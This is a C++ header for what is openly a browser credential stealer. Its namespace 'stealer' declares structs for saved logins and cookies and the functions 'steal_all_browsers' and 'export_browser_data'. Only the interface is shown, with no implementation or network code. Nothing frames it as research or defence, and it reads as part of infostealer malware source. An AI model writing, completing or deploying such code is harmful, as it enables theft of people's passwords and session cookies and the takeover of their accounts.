#pragma once
#include <string>
#include <vector>

namespace stealer {

struct Credential {
    std::string url, username, password;
};
struct Cookie {
    std::string host, name, value;
    bool is_secure; double expires;
};
struct BrowserData {
    std::string browser_name;
    std::vector<Credential> credentials;
    std::vector<Cookie> cookies;
};

std::vector<BrowserData> steal_all_browsers();
std::string export_browser_data(const std::vector<BrowserData>& data);

} // namespace stealer